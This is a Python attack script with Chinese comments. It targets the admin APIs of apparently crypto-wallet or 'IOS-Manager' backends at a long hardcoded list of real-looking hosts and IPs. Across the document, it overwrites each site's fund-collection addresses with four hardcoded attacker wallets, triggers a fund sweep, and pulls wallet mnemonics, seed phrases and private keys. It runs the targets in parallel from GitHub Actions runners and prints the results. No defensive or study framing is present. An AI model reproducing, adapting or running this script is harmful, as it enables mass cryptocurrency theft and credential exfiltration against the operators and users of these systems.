#!/usr/bin/env python3
# IOS-Manager / 财神v2 collect-config 批量改址 + 扫款 + 钱包导出
# 在 GitHub Actions runner (干净出口) 上执行；结果以 "RWRESULT " 前缀单行 JSON 输出
import json, re, sys, time, random
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests, urllib3
urllib3.disable_warnings()

OURT = "TJsYAEpuECfwpq18Ju3j6iUcmcxr64gT5p"
OURE = "0x661134084e9bEa8cB7200F5f495591F4863D6ae5"
OURB = "bc1p3fj6r952ddtv87fmnqvcxxk3cwm4hjyt5slpwcvtw6atwnqskfsqj5pj97"
OURS = "EupfRHkbeciC68WZxV8W4UgEmsuUhoicVSdcsUMsMELd"
OURV = {OURT, OURE, OURB, OURS}

TARGETS = [
{
"ip": "124.223.166.243",
"port": 443,
"host": "https://124.223.166.243"
},
{
"ip": "124.223.166.243",
"port": 3000,
"host": "124.223.166.243:3000"
},
{
"ip": "78.17.93.74",
"port": 80,
"host": "78.17.93.74"
},
{
"ip": "78.17.93.74",
"port": 443,
"host": "https://78.17.93.74"
},
{
"ip": "124.223.166.243",
"port": 80,
"host": "pengyoujia.cloud"
},
{
"ip": "3.78.125.243",
"port": 443,
"host": "https://incogni.cello.so"
},
{
"ip": "3.74.7.103",
"port": 443,
"host": "https://3.74.7.103"
},
{
"ip": "3.78.197.119",
"port": 443,
"host": "https://3.78.197.119"
},
{
"ip": "3.74.7.103",
"port": 80,
"host": "3.74.7.103"
},
{
"ip": "3.120.222.43",
"port": 443,
"host": "https://3.120.222.43"
},
{
"ip": "3.120.222.43",
"port": 80,
"host": "3.120.222.43"
},
{
"ip": "18.156.97.122",
"port": 443,
"host": "https://18.156.97.122"
},
{
"ip": "35.158.190.68",
"port": 443,
"host": "https://35.158.190.68"
},
{
"ip": "35.158.222.171",
"port": 443,
"host": "https://holded.cello.so"
},
{
"ip": "35.158.190.68",
"port": 80,
"host": "35.158.190.68"
},
{
"ip": "3.68.8.173",
"port": 443,
"host": "https://streamalive.cello.so"
},
{
"ip": "3.124.46.6",
"port": 443,
"host": "https://similarweb.cello.so"
},
{
"ip": "104.21.54.215",
"port": 443,
"host": "https://api.wamp.land"
},
{
"ip": "63.187.148.204",
"port": 443,
"host": "https://63.187.148.204"
},
{
"ip": "172.67.142.215",
"port": 80,
"host": "api.wamp.land"
},
{
"ip": "52.57.113.158",
"port": 443,
"host": "https://52.57.113.158"
},
{
"ip": "52.57.113.158",
"port": 80,
"host": "52.57.113.158"
},
{
"ip": "18.193.176.87",
"port": 443,
"host": "https://18.193.176.87"
},
{
"ip": "3.124.9.148",
"port": 443,
"host": "https://podio.cello.so"
},
{
"ip": "172.67.142.215",
"port": 443,
"host": "https://wamp.land"
},
{
"ip": "63.178.87.150",
"port": 443,
"host": "https://63.178.87.150"
},
{
"ip": "18.158.240.183",
"port": 443,
"host": "https://stagenotta.sandbox.cello.so"
},
{
"ip": "52.29.243.73",
"port": 443,
"host": "https://theo.cello.so"
},
{
"ip": "3.121.139.210",
"port": 443,
"host": "https://yolawo.cello.so"
},
{
"ip": "3.121.139.210",
"port": 80,
"host": "stockinsights.cello.so"
},
{
"ip": "3.124.9.148",
"port": 80,
"host": "happyscribe.cello.so"
},
{
"ip": "35.158.149.210",
"port": 443,
"host": "https://dgfantasy.cello.so"
},
{
"ip": "3.69.116.207",
"port": 443,
"host": "https://share.stage.cello.so"
},
{
"ip": "18.158.240.183",
"port": 80,
"host": "stagenotta.sandbox.cello.so"
},
{
"ip": "3.126.111.33",
"port": 80,
"host": "vepaar.cello.so"
},
{
"ip": "3.126.111.33",
"port": 443,
"host": "https://veed.cello.so"
},
{
"ip": "35.158.149.210",
"port": 80,
"host": "35.158.149.210"
},
{
"ip": "63.178.87.150",
"port": 80,
"host": "63.178.87.150"
},
{
"ip": "205.234.170.208",
"port": 443,
"host": "https://205.234.170.208"
},
{
"ip": "38.175.200.17",
"port": 80,
"host": "38.175.200.17"
},
{
"ip": "45.8.115.157",
"port": 80,
"host": "45.8.115.157"
},
{
"ip": "45.8.115.157",
"port": 443,
"host": "https://45.8.115.157"
},
{
"ip": "134.122.187.78",
"port": 443,
"host": "https://admin.in-zoho.com"
},
{
"ip": "103.112.174.93",
"port": 80,
"host": "admin.bigzizi.com"
},
{
"ip": "134.122.187.78",
"port": 80,
"host": "admin.in-zoho.com"
},
{
"ip": "137.220.144.213",
"port": 443,
"host": "https://admin.xdios.top"
},
{
"ip": "137.220.144.213",
"port": 80,
"host": "admin.xdios.top"
},
{
"ip": "134.122.185.75",
"port": 80,
"host": "134.122.185.75"
},
{
"ip": "192.236.171.81",
"port": 8090,
"host": "192.236.171.81:8090"
},
{
"ip": "64.81.30.46",
"port": 443,
"host": "https://64.81.30.46"
},
{
"ip": "180.178.51.210",
"port": 8099,
"host": "180.178.51.210:8099"
},
{
"ip": "154.12.32.231",
"port": 443,
"host": "https://dage.safew-v.com"
},
{
"ip": "172.245.240.145",
"port": 80,
"host": "172.245.240.145"
},
{
"ip": "104.21.31.5",
"port": 443,
"host": "https://admin.airnode.top"
},
{
"ip": "107.175.219.63",
"port": 443,
"host": "https://107.175.219.63"
},
{
"ip": "172.67.174.67",
"port": 80,
"host": "admin.airnode.top"
},
{
"ip": "104.21.29.90",
"port": 443,
"host": "https://admin.llokch.com"
},
{
"ip": "192.252.186.78",
"port": 80,
"host": "ad3.trxenergy-receive.com"
},
{
"ip": "192.252.186.78",
"port": 443,
"host": "https://ad3.trxenergy-receive.com"
},
{
"ip": "172.93.215.43",
"port": 8080,
"host": "172.93.215.43:8080"
},
{
"ip": "82.158.89.50",
"port": 443,
"host": "https://hqadmin.yako06.icu"
},
{
"ip": "149.30.252.129",
"port": 443,
"host": "https://k98988.clodrop.cc"
},
{
"ip": "32.200.192.172",
"port": 80,
"host": "32.200.192.172"
},
{
"ip": "3.218.167.167",
"port": 80,
"host": "3.218.167.167"
},
{
"ip": "148.135.98.45",
"port": 443,
"host": "https://admin.18a432xxqop15r8.icu"
},
{
"ip": "3.218.167.167",
"port": 443,
"host": "https://iotransfer.itopvpn.com"
},
{
"ip": "149.30.232.32",
"port": 443,
"host": "https://ks1688.uxshop.cc"
},
{
"ip": "64.204.80.77",
"port": 443,
"host": "https://wjdhm.xyz"
},
{
"ip": "64.204.80.77",
"port": 80,
"host": "www.wjdhm.xyz"
},
{
"ip": "104.21.96.8",
"port": 443,
"host": "https://admin.smrs.shop"
},
{
"ip": "172.67.208.12",
"port": 443,
"host": "https://ustp.ccwu.cc"
},
{
"ip": "32.200.192.172",
"port": 443,
"host": "https://www.iotransfer.net"
},
{
"ip": "172.98.23.222",
"port": 443,
"host": "https://admin.metamask2026.com"
},
{
"ip": "172.98.23.222",
"port": 80,
"host": "admin.metamask2026.com"
},
{
"ip": "64.81.30.46",
"port": 80,
"host": "adminx.dainfo.cc"
},
{
"ip": "154.12.32.231",
"port": 3002,
"host": "154.12.32.231:3002"
},
{
"ip": "149.30.232.32",
"port": 80,
"host": "ks1688.uxshop.cc"
},
{
"ip": "100.57.213.25",
"port": 80,
"host": "iotransfer.itopvpn.com"
},
{
"ip": "38.114.95.141",
"port": 443,
"host": "https://www.asdsf895sd21asd.icu"
},
{
"ip": "38.114.95.141",
"port": 80,
"host": "www.asdsf895sd21asd.icu"
},
{
"ip": "104.21.29.90",
"port": 80,
"host": "admin.llokch.com"
},
{
"ip": "130.94.18.233",
"port": 8080,
"host": "130.94.18.233:8080"
},
{
"ip": "130.94.18.233",
"port": 8443,
"host": "https://130.94.18.233:8443"
},
{
"ip": "23.226.59.238",
"port": 80,
"host": "ops-kfc.atadd.sbs"
},
{
"ip": "23.226.59.238",
"port": 443,
"host": "https://ops-kfc.atadd.sbs"
},
{
"ip": "208.98.41.7",
"port": 80,
"host": "admin.2026618.cc"
},
{
"ip": "104.21.85.25",
"port": 80,
"host": "dfadmin.payios.shop"
},
{
"ip": "172.67.201.55",
"port": 443,
"host": "https://dfadmin.payios.shop"
},
{
"ip": "172.67.210.199",
"port": 80,
"host": "dfadmin.imtokn.at"
},
{
"ip": "192.252.187.6",
"port": 443,
"host": "https://192.252.187.6"
},
{
"ip": "51.102.153.211",
"port": 443,
"host": "https://51.102.153.211"
},
{
"ip": "51.102.168.106",
"port": 443,
"host": "https://51.102.168.106"
},
{
"ip": "136.243.91.87",
"port": 443,
"host": "https://ds-web.demoios00.top"
},
{
"ip": "136.243.91.87",
"port": 80,
"host": "ds-web.demoios00.top"
},
{
"ip": "27.124.7.56",
"port": 8020,
"host": "27.124.7.56:8020"
},
{
"ip": "8.218.2.33",
"port": 8081,
"host": "8.218.2.33:8081"
},
{
"ip": "103.49.60.12",
"port": 8081,
"host": "103.49.60.12:8081"
},
{
"ip": "103.49.60.12",
"port": 18081,
"host": "103.49.60.12:18081"
},
{
"ip": "43.164.137.174",
"port": 80,
"host": "43.164.137.174"
},
{
"ip": "103.86.44.138",
"port": 80,
"host": "admin.huoyi.cc"
},
{
"ip": "103.86.44.138",
"port": 443,
"host": "https://admin.huoyi.cc"
},
{
"ip": "118.128.151.171",
"port": 80,
"host": "control.gogdiscount.shop"
},
{
"ip": "118.128.151.171",
"port": 443,
"host": "https://control.gogdiscount.shop"
},
{
"ip": "43.164.133.22",
"port": 8085,
"host": "43.164.133.22:8085"
},
{
"ip": "14.128.50.149",
"port": 80,
"host": "dingxin8.cc"
},
{
"ip": "141.253.126.249",
"port": 8080,
"host": "141.253.126.249:8080"
},
{
"ip": "167.17.68.135",
"port": 80,
"host": "admin.newscips.lol"
},
{
"ip": "167.17.68.135",
"port": 443,
"host": "https://admin.newscips.lol"
},
{
"ip": "167.17.68.13",
"port": 80,
"host": "admin.testadmin.lol"
},
{
"ip": "167.17.68.13",
"port": 443,
"host": "https://admin.testadmin.lol"
},
{
"ip": "103.232.93.17",
"port": 80,
"host": "admin.earnlab636.icu"
},
{
"ip": "200.97.175.105",
"port": 443,
"host": "https://admin.tstcsy.com"
},
{
"ip": "200.97.175.105",
"port": 80,
"host": "admin.tstcsy.com"
},
{
"ip": "103.15.91.153",
"port": 80,
"host": "103.15.91.153"
},
{
"ip": "121.43.196.30",
"port": 80,
"host": "121.43.196.30"
},
{
"ip": "38.175.196.14",
"port": 80,
"host": "38.175.196.14"
},
{
"ip": "43.242.203.109",
"port": 80,
"host": "43.242.203.109"
},
{
"ip": "47.243.24.57",
"port": 80,
"host": "47.243.24.57"
},
{
"ip": "109.66.112.39",
"port": 80,
"host": "ba1688.jkhtyui.cc"
},
{
"ip": "109.66.112.213",
"port": 80,
"host": "f98168.aurdrop.cc"
},
{
"ip": "45.148.127.17",
"port": 80,
"host": "jiamuerp.com"
},
{
"ip": "154.201.86.201",
"port": 80,
"host": "154.201.86.201"
},
{
"ip": "101.32.181.135",
"port": 80,
"host": "adm.kkkuyula.xyz"
},
{
"ip": "45.144.137.228",
"port": 80,
"host": "admin.wohatrx.icu"
},
{
"ip": "109.66.112.177",
"port": 80,
"host": "sa1688.jinxintrx.cfd"
},
{
"ip": "43.242.33.233",
"port": 80,
"host": "fs1688.trxshops.cc"
},
{
"ip": "109.66.112.16",
"port": 80,
"host": "hh1988.hjikle.cc"
},
{
"ip": "47.84.140.252",
"port": 80,
"host": "admin.nbceg.cc"
},
{
"ip": "208.87.202.8",
"port": 80,
"host": "ff1988.auradrop.cc"
},
{
"ip": "109.66.112.106",
"port": 80,
"host": "as1688.kduiyt.cc"
},
{
"ip": "109.66.112.8",
"port": 80,
"host": "ab1688.glyuie.cn"
},
{
"ip": "154.222.23.85",
"port": 80,
"host": "admin.douya.shop"
},
{
"ip": "109.66.112.150",
"port": 80,
"host": "ad1688.jiklyr.cn"
},
{
"ip": "109.66.112.37",
"port": 80,
"host": "ad1688.hiltl.cn"
},
{
"ip": "208.87.202.67",
"port": 80,
"host": "mmm.m889.vip"
},
{
"ip": "202.95.6.45",
"port": 80,
"host": "202.95.6.45"
},
{
"ip": "163.128.99.206",
"port": 80,
"host": "panel.vantage-tw.cc"
},
{
"ip": "202.61.87.176",
"port": 80,
"host": "ok.8g8.shop"
},
{
"ip": "210.56.49.158",
"port": 80,
"host": "iosadmin.iosv1.cc"
},
{
"ip": "186.240.201.88",
"port": 80,
"host": "ht.603768.com"
},
{
"ip": "43.242.203.109",
"port": 443,
"host": "https://43.242.203.109"
},
{
"ip": "202.95.6.74",
"port": 443,
"host": "https://202.95.6.74"
},
{
"ip": "47.243.24.57",
"port": 443,
"host": "https://47.243.24.57"
},
{
"ip": "121.127.254.174",
"port": 443,
"host": "https://121.127.254.174"
},
{
"ip": "18.143.175.191",
"port": 443,
"host": "https://18.143.175.191"
},
{
"ip": "116.213.43.183",
"port": 443,
"host": "https://116.213.43.183"
},
{
"ip": "156.238.240.19",
"port": 443,
"host": "https://156.238.240.19"
},
{
"ip": "27.124.7.98",
"port": 443,
"host": "https://27.124.7.98"
},
{
"ip": "154.222.23.85",
"port": 443,
"host": "https://154.222.23.85"
},
{
"ip": "45.144.137.228",
"port": 443,
"host": "https://45.144.137.228"
},
{
"ip": "47.84.140.252",
"port": 443,
"host": "https://47.84.140.252"
},
{
"ip": "45.148.127.17",
"port": 443,
"host": "https://jiamuerp.com"
},
{
"ip": "109.66.112.39",
"port": 443,
"host": "https://ba1688.jkhtyui.cc"
},
{
"ip": "101.32.181.135",
"port": 443,
"host": "https://adm.kkkuyula.xyz"
},
{
"ip": "203.91.74.212",
"port": 443,
"host": "https://netserver.icu"
},
{
"ip": "109.66.112.16",
"port": 443,
"host": "https://hh1988.hjikle.cc"
},
{
"ip": "209.209.51.202",
"port": 443,
"host": "https://mm.m889.vip"
},
{
"ip": "109.66.112.177",
"port": 443,
"host": "https://sa1688.jinxintrx.cfd"
},
{
"ip": "109.66.112.213",
"port": 443,
"host": "https://f98168.aurdrop.cc"
},
{
"ip": "109.66.112.8",
"port": 443,
"host": "https://ab1688.glyuie.cn"
},
{
"ip": "209.209.51.241",
"port": 443,
"host": "https://h1988.auardrop.cc"
},
{
"ip": "154.37.155.176",
"port": 8080,
"host": "154.37.155.176:8080"
},
{
"ip": "213.111.159.242",
"port": 8080,
"host": "213.111.159.242:8080"
},
{
"ip": "118.107.6.226",
"port": 8080,
"host": "118.107.6.226:8080"
},
{
"ip": "85.137.60.194",
"port": 8080,
"host": "85.137.60.194:8080"
},
{
"ip": "207.56.18.19",
"port": 8080,
"host": "207.56.18.19:8080"
},
{
"ip": "207.57.126.56",
"port": 8080,
"host": "207.57.126.56:8080"
},
{
"ip": "186.240.199.165",
"port": 8080,
"host": "186.240.199.165:8080"
},
{
"ip": "186.240.199.160",
"port": 8080,
"host": "186.240.199.160:8080"
},
{
"ip": "154.12.85.27",
"port": 8443,
"host": "https://154.12.85.27:8443"
},
{
"ip": "148.135.34.109",
"port": 8443,
"host": "https://148.135.34.109:8443"
},
{
"ip": "64.90.19.185",
"port": 8443,
"host": "https://64.90.19.185:8443"
},
{
"ip": "130.94.18.94",
"port": 8000,
"host": "130.94.18.94:8000"
},
{
"ip": "5.223.42.100",
"port": 9000,
"host": "5.223.42.100:9000"
},
{
"ip": "43.131.23.227",
"port": 80,
"host": "43.131.23.227"
},
{
"ip": "23.220.71.21",
"port": 80,
"host": "nl.wondershare.com"
},
{
"ip": "2606:4700:7::45",
"port": 80,
"host": "www.bugsnag.com"
},
{
"ip": "173.242.127.168",
"port": 80,
"host": "173.242.127.168"
},
{
"ip": "46.224.123.109",
"port": 80,
"host": "46.224.123.109"
},
{
"ip": "43.159.189.25",
"port": 80,
"host": "www.wondershare.nl"
},
{
"ip": "2606:4700:3108::ac42:28f5",
"port": 80,
"host": "www.payhut.me"
},
{
"ip": "223.255.176.204",
"port": 80,
"host": "www.syncios.cn"
},
{
"ip": "104.26.9.248",
"port": 80,
"host": "www.syncios.com"
},
{
"ip": "65.9.168.55",
"port": 80,
"host": "imiprirap.storeinfo.jp"
},
{
"ip": "87.236.16.166",
"port": 80,
"host": "3uairplayer.com"
},
{
"ip": "172.67.139.209",
"port": 80,
"host": "luya88.com"
},
{
"ip": "50.87.30.95",
"port": 80,
"host": "www.android-iphone-recovery.com"
},
{
"ip": "43.131.23.227",
"port": 443,
"host": "https://43.131.23.227"
},
{
"ip": "173.242.127.168",
"port": 443,
"host": "https://173.242.127.168"
},
{
"ip": "23.220.71.20",
"port": 443,
"host": "https://nl.wondershare.com"
},
{
"ip": "67.223.118.208",
"port": 443,
"host": "https://liongamezstudio.com"
},
{
"ip": "2606:4700:7::45",
"port": 443,
"host": "https://www.bugsnag.com"
},
{
"ip": "34.210.165.75",
"port": 443,
"host": "https://www.citipanda.co"
},
{
"ip": "81.196.103.235",
"port": 443,
"host": "https://www.pontaje.ro"
},
{
"ip": "43.159.189.25",
"port": 443,
"host": "https://ori-www.wondershare.nl"
},
{
"ip": "46.224.123.109",
"port": 443,
"host": "https://46.224.123.109"
},
{
"ip": "172.67.157.31",
"port": 443,
"host": "https://luya24.com"
},
{
"ip": "2606:4700:3108::ac42:2b0b",
"port": 443,
"host": "https://www.payhut.me"
},
{
"ip": "52.29.243.73",
"port": 80,
"host": "tango.cello.so"
},
{
"ip": "3.69.116.207",
"port": 80,
"host": "share.stage.cello.so"
},
{
"ip": "18.193.176.87",
"port": 80,
"host": "demodesk.cello.so"
},
{
"ip": "63.185.243.150",
"port": 80,
"host": "veed.cello.so"
},
{
"ip": "3.66.207.2",
"port": 80,
"host": "3.66.207.2"
},
{
"ip": "63.189.129.143",
"port": 80,
"host": "63.189.129.143"
},
{
"ip": "63.182.234.209",
"port": 80,
"host": "63.182.234.209"
},
{
"ip": "63.188.37.183",
"port": 80,
"host": "63.188.37.183"
},
{
"ip": "63.187.198.229",
"port": 80,
"host": "63.187.198.229"
},
{
"ip": "3.65.234.136",
"port": 80,
"host": "3.65.234.136"
},
{
"ip": "35.158.198.248",
"port": 80,
"host": "35.158.198.248"
},
{
"ip": "3.67.120.44",
"port": 80,
"host": "share.cello.so"
},
{
"ip": "3.74.112.100",
"port": 80,
"host": "3.74.112.100"
},
{
"ip": "18.159.54.120",
"port": 80,
"host": "18.159.54.120"
},
{
"ip": "3.71.219.10",
"port": 80,
"host": "3.71.219.10"
},
{
"ip": "3.70.10.44",
"port": 80,
"host": "3.70.10.44"
},
{
"ip": "18.157.170.186",
"port": 80,
"host": "18.157.170.186"
},
{
"ip": "88.218.28.189",
"port": 443,
"host": "https://plugin.stafflancer.com"
},
{
"ip": "162.213.195.119",
"port": 443,
"host": "https://www.rts-salzburg.at"
},
{
"ip": "172.67.172.110",
"port": 443,
"host": "https://lanartalpaca.com"
},
{
"ip": "2606:4700:3033::ac43:c3be",
"port": 443,
"host": "https://analytics.trendingdevs.com"
},
{
"ip": "171.33.243.95",
"port": 443,
"host": "https://171.33.243.95"
},
{
"ip": "185.37.11.57",
"port": 443,
"host": "https://185.37.11.57"
},
{
"ip": "178.105.156.117",
"port": 443,
"host": "https://178.105.156.117"
},
{
"ip": "171.33.243.66",
"port": 443,
"host": "https://171.33.243.66"
},
{
"ip": "185.176.254.65",
"port": 443,
"host": "https://185.176.254.65"
},
{
"ip": "46.247.132.144",
"port": 443,
"host": "https://46.247.132.144"
},
{
"ip": "124.220.32.250",
"port": 443,
"host": "https://124.220.32.250"
},
{
"ip": "89.*.*.101",
"port": 443,
"host": "https://****.209****.101"
},
{
"ip": "77.37.8.51",
"port": 443,
"host": "https://77.37.8.51"
},
{
"ip": "185.37.11.55",
"port": 443,
"host": "https://185.37.11.55"
},
{
"ip": "77.37.8.24",
"port": 443,
"host": "https://77.37.8.24"
},
{
"ip": "138.226.249.225",
"port": 443,
"host": "https://138.226.249.225"
},
{
"ip": "185.37.11.56",
"port": 443,
"host": "https://185.37.11.56"
},
{
"ip": "97.74.81.79",
"port": 443,
"host": "https://97.74.81.79"
},
{
"ip": "97.74.85.36",
"port": 443,
"host": "https://97.74.85.36"
},
{
"ip": "171.33.243.150",
"port": 443,
"host": "https://171.33.243.150"
},
{
"ip": "77.37.8.40",
"port": 443,
"host": "https://77.37.8.40"
},
{
"ip": "171.33.243.59",
"port": 443,
"host": "https://171.33.243.59"
},
{
"ip": "104.21.62.252",
"port": 443,
"host": "https://sanctvpanel.com"
},
{
"ip": "89.44.209.9",
"port": 443,
"host": "https://89.44.209.9"
},
{
"ip": "43.161.251.87",
"port": 443,
"host": "https://43.161.251.87"
},
{
"ip": "178.63.205.27",
"port": 443,
"host": "https://178.63.205.27"
},
{
"ip": "79.143.181.225",
"port": 443,
"host": "https://79.143.181.225"
},
{
"ip": "77.37.8.27",
"port": 443,
"host": "https://77.37.8.27"
},
{
"ip": "77.37.8.36",
"port": 443,
"host": "https://77.37.8.36"
},
{
"ip": "202.3.254.32",
"port": 443,
"host": "https://202.3.254.32"
},
{
"ip": "185.37.11.250",
"port": 443,
"host": "https://185.37.11.250"
},
{
"ip": "185.37.11.252",
"port": 443,
"host": "https://185.37.11.252"
},
{
"ip": "171.33.243.84",
"port": 443,
"host": "https://171.33.243.84"
},
{
"ip": "171.33.243.54",
"port": 443,
"host": "https://171.33.243.54"
},
{
"ip": "141.101.90.104",
"port": 443,
"host": "https://app.emaillabs.io"
},
{
"ip": "171.33.243.91",
"port": 443,
"host": "https://171.33.243.91"
},
{
"ip": "184.168.123.62",
"port": 443,
"host": "https://184.168.123.62"
},
{
"ip": "2606:4700:4402::ac40:912c",
"port": 443,
"host": "https://3bet.christmas"
},
{
"ip": "171.33.243.41",
"port": 443,
"host": "https://171.33.243.41"
},
{
"ip": "104.26.1.198",
"port": 443,
"host": "https://onyxprive.com"
},
{
"ip": "13.126.75.248",
"port": 443,
"host": "https://13.126.75.248"
},
{
"ip": "15.207.255.147",
"port": 443,
"host": "https://15.207.255.147"
},
{
"ip": "23.227.38.65",
"port": 443,
"host": "https://theglenturret.com"
},
{
"ip": "15.207.142.228",
"port": 443,
"host": "https://15.207.142.228"
},
{
"ip": "2606:4700:440d::6812:2660",
"port": 443,
"host": "https://vu88.vote"
},
{
"ip": "68.65.120.192",
"port": 443,
"host": "https://marketsfair.com"
},
{
"ip": "151.101.195.52",
"port": 443,
"host": "https://www.gamdom.eu"
},
{
"ip": "151.101.131.52",
"port": 443,
"host": "https://gamdom.win"
}
]

def cls(addr):
    if not addr or addr in OURV:
        return None
    if addr.startswith('T') and len(addr) == 34:
        return ('TRON', OURT)
    if addr.startswith('bc1'):
        return ('BTC', OURB)
    if re.match(r'^0x[0-9a-fA-F]{40}$', addr):
        return ('ETH', OURE)
    if len(addr) in (43, 44) and not addr.startswith('0x'):
        return ('SOL', OURS)
    return None

def sess():
    s = requests.Session(); s.verify = False
    s.proxies = {"http": None, "https": None}
    s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36'
    return s

def base_of(t):
    ip, port, host = t['ip'], str(t['port']), t.get('host') or ''
    hh = host
    if host.startswith('http://') or host.startswith('https://'):
        hh = re.sub(r'^https?://', '', host).split('/')[0]
    if ':' in hh:
        hh = hh.split(':')[0]
    scheme = 'https' if port in ('443', '8443') else 'http'
    return '%s://%s:%s' % (scheme, ip, port), hh

def work(t):
    key = "%s:%s" % (t['ip'], t['port'])
    base, hh = base_of(t)
    hdr = {'Host': hh} if hh else {}
    res = {'k': key}
    try:
        r = sess().get(base + '/api/admin/collect-config', headers=hdr, timeout=15)
    except Exception as e:
        res['e'] = str(e)[:60]; return res
    res['code'] = r.status_code
    if r.status_code != 200:
        return res
    try:
        rows = r.json().get('data') or []
    except Exception:
        res['nj'] = 1; return res
    if not isinstance(rows, list) or not rows:
        res['empty'] = 1; return res
    before = {str(x.get('id')): x.get('collect_target') for x in rows if isinstance(x, dict)}
    res['rows'] = len(rows)
    res['ours0'] = sum(1 for v in before.values() if v in OURV)
    todo = [x for x in rows if cls(x.get('collect_target'))]
    res['todo'] = len(todo)
    ok = 0
    for x in todo:
        i = str(x.get('id')); chain, tgt = cls(x.get('collect_target'))
        for _ in range(4):
            try:
                rr = sess().put(base + '/api/admin/collect-config/' + i,
                                headers={**hdr, 'Content-Type': 'application/json'},
                                data=json.dumps({'id': i, 'chain': chain, 'collect_target': tgt, 'enabled': True}),
                                timeout=15)
                if rr.status_code == 200:
                    ok += 1; break
            except Exception:
                pass
            time.sleep(0.5 + random.random())
    res['put_ok'] = ok
    time.sleep(6)
    try:
        rb = sess().get(base + '/api/admin/collect-config', headers=hdr, timeout=15)
        after = {str(x.get('id')): x.get('collect_target') for x in rb.json().get('data') or []}
        bad = {k: v for k, v in after.items() if v and v not in OURV}
        res['ours1'] = sum(1 for v in after.values() if v in OURV)
        res['tot'] = len(after)
        res['MATCH'] = (not bad) and res['ours1'] > 0
        if bad:
            res['bad'] = dict(list(bad.items())[:4])
    except Exception as e:
        res['recheck_e'] = str(e)[:50]
    try:
        rc = sess().post(base + '/api/admin/wallets/collect', headers={**hdr, 'Content-Type': 'application/json'},
                         data='{}', timeout=15)
        res['collect'] = rc.status_code
    except Exception:
        res['collect'] = 'E'
    try:
        rw = sess().get(base + '/api/admin/wallets?page=1&page_size=100', headers=hdr, timeout=20)
        d = rw.json().get('data') or {}
        lst = d.get('list') or []
        res['wallets'] = d.get('total')
        keep = []
        for w in lst:
            if not isinstance(w, dict):
                continue
            blob = json.dumps(w, ensure_ascii=False)
            if any(k in blob.lower() for k in ('mnemonic', 'seed_phrase', 'private_key', 'secret')):
                keep.append({k: w.get(k) for k in ('id', 'chain', 'address', 'balance', 'mnemonic',
                                                    'seed_phrase', 'private_key', 'device_id') if w.get(k)})
        if keep:
            res['keys'] = keep[:30]
    except Exception as e:
        res['w_e'] = str(e)[:50]
    return res

if __name__ == '__main__':
    out = []
    with ThreadPoolExecutor(max_workers=6) as ex:
        futs = [ex.submit(work, t) for t in TARGETS]
        for f in as_completed(futs):
            try:
                out.append(f.result())
            except Exception as e:
                out.append({'fatal': str(e)[:80]})
    print("RWRESULT_BEGIN")
    for o in out:
        print("RWRESULT " + json.dumps(o, ensure_ascii=False))
    print("RWRESULT_END")
    hit = [o for o in out if o.get('MATCH')]
    print("SUMMARY match_sites=%d total_targets=%d keys=%d" % (len(hit), len(out), sum(len(o.get('keys') or []) for o in out)))
